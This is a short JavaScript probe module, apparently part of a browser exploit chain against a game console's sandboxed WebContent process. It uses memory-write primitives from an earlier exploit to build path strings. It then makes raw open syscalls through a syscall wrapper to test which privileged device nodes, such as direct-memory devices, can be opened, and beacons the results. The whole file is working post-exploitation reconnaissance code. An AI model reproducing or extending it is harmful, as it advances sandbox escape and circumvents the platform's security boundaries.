// probe337 — which listed /dev nodes can actually be opened by WebContent?
// Candidates chosen for utility: dmem0/1/2 (direct memory + mmap_dmem lane),
// dbggc (debug gc), uvd_dec/uvd_enc, fttrm, gic, ajm, dce, rng, sce_zlib.
// Each opened O_RDWR; report fd (>=0 = success). No ioctls.
globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = false;
const PATHS = ['/dev/dmem0', '/dev/dmem1', '/dev/dmem2', '/dev/dbggc', '/dev/uvd_dec',
               '/dev/uvd_enc', '/dev/fttrm', '/dev/gic', '/dev/ajm', '/dev/dce',
               '/dev/rng', '/dev/sce_zlib'];
function poc_prepare() {
  const ptrs = PATHS.map((s) => {
    const p = malloc(32);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i));
    write8(p + s.length, 0);
    return p;
  });
  globalThis.POC_DIR_PTRS = ptrs;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const calls = [];
  for (let i = 0; i < PATHS.length; i++) {
    calls.push({ rax: 5, address: t.syscall_wrapper, args: [POC_DIR_PTRS[i], 2], tag: 'o' + i });
  }
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV;
  const out = [];
  for (let i = 0; i < PATHS.length; i++) {
    const r = v[1 + i];
    const fd = r === null ? null : Number(BigInt.asIntN(64, r));
    out.push(PATHS[i].replace('/dev/', '') + '=' + (fd === null ? 'x' : fd));
  }
  globalThis.POC_OPEN_RESULT = out.join(' ');
  return true;
}
function poc_finish() {
  beacon('P337', globalThis.POC_OPEN_RESULT || 'none');
}
